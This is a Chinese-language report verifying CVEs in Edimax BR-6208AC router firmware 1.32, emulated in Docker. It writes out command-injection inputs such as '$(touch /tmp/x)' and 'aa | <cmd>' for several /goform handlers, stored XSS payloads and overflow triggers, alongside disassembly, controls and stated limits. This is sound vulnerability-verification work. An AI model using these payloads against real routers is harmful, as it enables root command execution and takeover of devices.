# BR-6208AC v1.32 — 同批 CVE 复现（AVD 列表）

数据源说明：`avd.aliyun.com` 的 API 与页面都返回同一份 26,913 字节的 JS 反爬挑战页
（`function M(){var GH=[...` 混淆脚本），取不到 JSON。改用 NVD
`keywordSearch=BR-6208AC`，返回 **27 条**，覆盖同一批 CVE。**AVD 页面本身未取到，
所以不能断言与 AVD 列表逐条一致。**

镜像 `yixuan/edimax-br6208ac:1.32`，厂商 `bin/webs` 原件，qemu-user，二进制未改。
交付形式：`yixuan-edimax-br6208ac-1.32.tar` + 同名 `.sha256`，已 `docker load`
后重跑过一条验证。

## 总表

| CVE | 端点 / 参数 | 记录定性 | 实测 | 结论 |
|---|---|---|---|---|
| 122051 | `/goform/mp` `command` | 命令注入 | `aa \| <cmd>` → root | ✔ 一致 |
| 108916 | `/goform/formAccept` `submit-url` | 命令注入 | 原样进 `system()` | ✔ 一致 |
| 108915 | `formWlanMP` `ateBW` | 缓冲区溢出 | `$( )` 被执行 → root | **机制不符**（实为注入） |
| 108918 | `formWlanMP` `readE2P` | 命令注入 | `$( )` 被执行 → root | ✔ 一致 |
| 108914 | `formWlSiteSurvey` `ifname` | 缓冲区溢出 | 写只读段，1 字节即崩 | **机制不符**（实为 rodata 写） |
| 108934 | `formUrlb` `URLB` | XSS | `<td>` 内原样 | ✔ 一致 |
| 108935 | `formPortFw` `comment` | XSS | `<td>` 内原样 | ✔ 一致 |
| 116227 | `formVirtualSv` `comment` | XSS | `<td>` 内原样 | ✔ 一致 |
| 108936 | `formQoS` `ruleName` | XSS | `<td>` 内原样 | ✔ 一致 |
| 108917 | `formAutoFWupgrade` `tftpsIP` | 命令注入 | `$( )` 被执行 → root | ✔ 一致（复测后） |

10 条复现，0 条未复现。两处机制与记录描述不一致，下面分别说明。

另有一条同函数的记录，结论是**记录本身不成立**：

| CVE | 端点 / 参数 | 记录定性 | 实测 | 结论 |
|---|---|---|---|---|
| 147359 | `formDNSProxyrules` `deleteSelProxyrules` | 溢出 | 1500 / 3000 字节均不崩；正控 `addSelIndex` 1200 字节必崩 | **未复现**（参数不对） |

147359 和 147360（`REPORT.md`）指向同一个 `formDNSProxyrules`，记录的参数名一个
是 `deleteSelProxyrules`、一个是 `url1`，实测能溢出的却是第三个 `addSelIndex`。
三个名字、一个 bug。147359 的 PoC 因此做的是**负结果 + 正控**：证明
`deleteSelProxyrules` 无害，同时证明这套测试确实能看出崩溃——没有正控的话，
「没崩」无法区分「参数无害」和「请求根本没到 handler」。

> **v2 更正**：本表 v1 把 108917 记为「未复现」。那是错的，原因是我自己的
> 两个工具错误，见 §4。现已复现。另新增 147359 的负结果（记录参数不成立）。

---

## 1. 命令注入（3 条，root）

### 1.1 CVE-2026-108916 — `/goform/formAccept`

整个 handler 只有十几条指令：取 `submit-url` → 直接交 `system()` → 用返回值重定向。

```
0x0044f968   websGetVar(..., "submit-url")
0x0044f984   move a0, v0
0x0044f988   system(a0)
```

无过滤、无前缀。证据是一次请求创建了文件：

```
POST /goform/formAccept   submit-url=touch /tmp/acc_marker
→ /fw/var/acc_marker 存在
```

（chroot 内 `/tmp` 是指向 `/var` 的符号链接。）

### 1.2 CVE-2026-122051 — `/goform/mp`

拼成 `/bin/rftest.sh <command> > /tmp/rftest.out` 交给 `system()`。`;` 被截断，
所以可用的是管道形式 `aa | <cmd>`：

```
command=aa | touch /tmp/mp_x        → 文件创建   ✔
command=aa ; touch /tmp/mp_semi     → 未执行     ✔（对照，证明 ; 确实被截断）
```

这条对照是必要的：只证明「能注入」不足以说明行为，`;` 不生效是它的实际特征。

### 1.3 CVE-2026-108915 / 108918 — `formWlanMP`

handler 把 23 个字段 `sprintf` 进 `/bin/rftest_old.sh %s %s ...`（29 个 `%s`），
空字段填 `"null"`，然后无条件 `system()`。

**记录说 108915 是「缓冲区溢出」，实测是命令注入。** `ateBW` 是命令的一个参数，
不是栈缓冲区。两者都用命令替换验证：

```
ateBW='$(touch /tmp/x)'    → 文件创建（root）
readE2P='$(touch /tmp/x)'  → 文件创建（root）
```

**一个必须说清的前提**：固件里**没有** `/bin/rftest_old.sh`，只有 `rftest.sh`
（`unsquashfs -l` 与 pristine rootfs 双向确认）。这不影响可利用性 ——
shell 先做命令替换、再去找那个不存在的脚本，所以 `$( )` 照样执行。
测试是在**未装任何东西的 pristine 容器**上跑的，suite 里有一条 setup 断言专门
盯这个缺失，避免以后有人误以为要靠补文件才能成立。

---

## 2. CVE-2026-108914 — 机制与记录不符

记录写「buffer overflow」。实际：

```
0x0046c4f8   websGetVar(..., "ifname")
0x0046c518   move a1, v0            ; a1 = ifname
0x0046c520   addiu a0, a0, -0x1520  ; a0 = 0x4aeae0  ← 常量地址
             strcpy(a0, a1)
```

`0x4aeae0` 落在 **R+X 段**（`PT_LOAD` 1 到 `0x4b3710`），那里的字节就是字符串
`"chan"`。往只读段写，与长度无关。

实测闭合：

```
ifname=（空）    → HTTP 200，daemon 存活
ifname=x（1 字节）→ SIGSEGV，日志 "caught SIGSEGV, dumping core"
```

**1 字节即崩**，不是溢出。定性应是「写只读内存导致拒绝服务」，可远程触发。
记录写 overflow 是错的，但漏洞本身真实。

---

## 3. 四条存储型 XSS

判据与上一轮一致，四条同时成立：POST 200 → 下次 GET 仍在 → **逐字节未转义** →
**在 `<td>` 内**。

```
108934 fw_urlblock.asp      <td class="listtableText"><img src=x onerror=alert(3)></td>
108935 adv_portforward.asp  <td>&nbsp;<img src=x onerror=alert(1)></td>
116227 adv_virtserver.asp   <td>&nbsp;<img src=x onerror=alert(2)></td>
108936 qos.asp              <td><img src=x onerror=alert(4)></td>
```

字段名与 6288ACL 不同，按页面实际字段来：`formPortFw`/`formVirtualSv` 用
`comment`（不是 `Comment`）、`fromPort`/`toPort`、`protocol` 取 `0/1/2`；
`formQoS` 用 `ruleName`（不在表单里，但 handler 读它）。

**`br0` 前置条件**：`formPortFw`/`formVirtualSv`/`formQoS` 的校验用
`ioctl(SIOCGIFADDR,"br0")`，接口不存在就把任何地址判为不在子网。必须是
`ip link add br0 type dummy` **再配地址** —— 只建接口不配地址，校验照样失败。
这条我踩过，写进 `suite.py` 的 `prepare()`。

---

## 4. CVE-2026-108917 — 已复现（v1 判「未复现」是错的）

v1 里这一节写的三条理由，逐条都是我的错，留在这里当反面记录：

**（1）「`tftpsIP` 没有直接的 lui/addiu 引用」——扫描器坏了。**
capstone 的线性反汇编从 `0x400000` 开始，那里是 ELF 头，第一个字就是非法指令，
`list(md.disasm(...))` 直接停下返回。当时拿到 0 条指令就下了「无引用」的结论。
**一个返回空结果的扫描器不会报错，它只会安静地给出错误答案。**

改成遇错 `+4` 重同步后，扫到 166,118 条指令，命中立刻出来：

```
0x451188  lui   $a1, 0x4b
0x451194  addiu $a1, $a1, -0x6b64    ; -> 0x4a949c "tftpsIP"
0x4513ec  sprintf(dst, "cd /tmp; tftp -g -r %s %s", zipfile, tftpsIP)
0x45140c  system(dst)
```

顺带一提，v1 里「`tftpsIP5` 也试过、同样无效」也是同一个错：`0x4a94b4`
`"tftpsIP5 ERROR"` 同样有引用（`0x4511c4`），它根本不是参数名，是错误提示。

**（2）「`action=vpn` 返回 `<ERR_MSG>`，分支不可达」——参数没给全。**
`vpn` 分支在 sprintf 之前有三道 `websGetVar` 空值检查，顺序实测为：

| 缺哪个 | 返回 |
|---|---|
| `tftpsIP` | `tftpsIP5 ERROR` |
| `zipfile` | `zipfile ERROR` |
| `md5file` | `md5file ERROR`（**静默，不调 `system()`**） |

v1 只给了 `tftpsIP`，撞在 `zipfile`/`md5file` 上就返回了，于是判「不可达」。
三个都给齐之后 `system()` 正常执行。

**（3）「日志里连 `action=` 都没打印」——我读错了日志文件。**
那个 `printf("action=%s \n")` 走的是固件里的 stdout，不落在
`/var/log/br6208-boot.log`（那里只有 boa 自己的几行）。用「日志里没有」
去证明「代码没执行」，前提是日志真的接了 stdout，这里并不成立。

**实测结果**：`tftpsIP=$(touch /tmp/x)` + 非空 `zipfile` + 非空 `md5file`
+ `action=vpn` → 文件被创建，属主 `root`。响应体仍是 `error to fopen`
（tftp 拿不到文件），所以**响应文本不能当成功判据**，PoC 判的是文件。

附带一条产品事实：`/autofwdownload.asp` 页面只发 `check_version` /
`checkFWfile` / `install_FW` / `killps` / `fail`，**从不发 `vpn`**。
也就是说这个注入路径不在页面的正常流程上，但 handler 接受该值。

---

## 5. 与上一轮 147359/147360 的关系

这两条也点名 `formDNSProxyrules`，参数分别是 `deleteSelProxyrules` 和 `url1`。
本轮顺带复核：

```
deleteSelProxyrules  len=1500 / 3000  → 存活
deleteAllProxyrules  len=3000         → 存活
url1                 len=4000         → 存活（strlen<50 门控）
addSelIndex          len=1200         → SIGSEGV（正控）
```

这三行各有出处，不是复述：`deleteSelProxyrules` / `deleteAllProxyrules` 与
`addSelIndex` 正控见 `cves/CVE-2026-147359/poc.log`；`url1` 见
`cves/CVE-2026-147360/poc.log` 的两条反向对照。

**同一个函数、同一处溢出，三条记录给了三个不同的参数名，只有 `addSelIndex`
是真的。** 这是连续的错误归因，不是孤立笔误。

147359 的 PoC 因此不是「打一下没成」，而是**带正控的负结果**：同一 handler、
同样请求形状，只把参数换成 `addSelIndex` 就必然崩。没有这条正控，「没崩」
分不清是「参数无害」还是「请求根本没到 handler」，而这两种结论完全不同。

---

## 6. 工程改动

`docker/entrypoint.sh` 修了一个 harness 缺陷：webs 在**启动阶段**就退出时，
entrypoint 直接 `exit 1` 导致整个容器死掉。于是「某个 handler 每次请求都崩」
表现为「容器挂了」，看起来像环境坏了而不是漏洞。

```
原：webs exited immediately → FATAL → exit 1
现：交给 supervisor 重启，只记一条日志
```

修复前后对比（`formWlSiteSurvey`）：

```
修复前：容器退出码 1，docker ps 里看不到
修复后：webs restarted pid=25 → listening again on :80
```

---

## 7. 复现

一条命令跑完一条 CVE：自己起容器、自己抓包、自己写结论。

```sh
./run-one.sh CVE-2026-108917
```

它做四件容易做错的事（每一步都是先失败过才这么写的）：

1. 存活探测打 `/inter_dnsproxy.asp`，**不打 `/index.asp`**——那个返回 401，
   会把健康的 daemon 判成死的
2. 等 `dumpcap` 自己打印 `Capturing on` 再发请求。pcapng 头在打开文件的瞬间
   就存在了，「文件存在」说明不了任何事
3. `SIGINT` 之后等它打印 `Packets captured:` 再读。trailer 是异步写的，
   早读会在一份完整抓包上报 `Number of packets: 0`
4. `capinfos` 打的是 `1,034` 这种带千分位的数，不剥掉逗号 `[ -gt ]` 会失效

`--privileged` 是为了 binfmt 生效、`system()` 走固件自带的 MIPS `/bin/sh`。
非特权模式下 `system()` 退到 x86 busybox，注入仍然成立但保真度低一档。

判定项都带反向对照（`;` 不生效、`ifname` 空值不崩、未转义、147359 的正控、
108917 的 md5file 前置），避免「200 就算过」。

## 8. 未验证

- **AVD 列表本身没取到**（反爬），用的是 NVD 的 27 条，两者可能有出入
- 命令注入走的是 qemu 里的固件 shell，**不是真机**；真机的 `/bin/sh` 行为一致，
  但没有设备可验
- XSS 只证明「原样、未转义、在 `<td>` 内」，**没有开浏览器看弹窗**
- 147360 的栈溢出**只到覆盖 saved ra，没有拿到 PC 控制**，不声明 RCE
- 108917 的注入是**单条建文件命令**，没有拿 shell、没有反弹连接；
  另外它需要 `action=vpn`，而页面从不发这个值——所以「远程可利用」要打折扣，
  能发任意 POST 的攻击者才用得上
- **认证未评估**：本仿真里认证代码不执行（`admin:wrongpw`、`nouser:x`、
  无 `Authorization` 头全部 200），所以不声明「未认证」也不反驳 PR:N/PR:L
- 其余 1.03/1.02 专有条目（`formStaDrvSetup`、`formRoute`、`formALGSetup`、
  `setWAN`、`formPPPoeSetup` 等）未测——当前镜像是 1.32

## 9. 产物

```
run-one.sh                       一条 CVE：起容器 → 抓包 → 判 → 落 checksum
mkindex.py                       从磁盘内容生成 cves/INDEX.md，不手写
poc/lib6208.py                   共用库，踩过的坑写在 docstring 里
poc/CVE-2026-<id>.py             12 个独立 PoC，一条一个文件
poc/suite.py                     旧的批量脚本（早期 9 条，保留作记录）
cves/<CVE>/poc.log               该条完整运行记录（含 CASE_RESULT）
cves/<CVE>/transcript.txt        run-one.sh 的完整输出
cves/<CVE>/SHA256SUMS            poc.log + transcript.txt 校验
evidence/<CVE>.pcap              一 CVE 一抓包，只含该端点流量
evidence/<CVE>.pcap.sha256       pcap 校验（在 evidence/ 目录内 `sha256sum -c`）
cves/INDEX.md                    12 条总表，由 mkindex.py 生成
REPORT.md                        147360 单条报告
REPORT-BATCH.md                  本文件
docker/                          Dockerfile + entrypoint（已修 harness 缺陷）
```

镜像 `yixuan/edimax-br6208ac:1.32` 存为
`yixuan-edimax-br6208ac-1.32.tar` + 同名 `.sha256`。
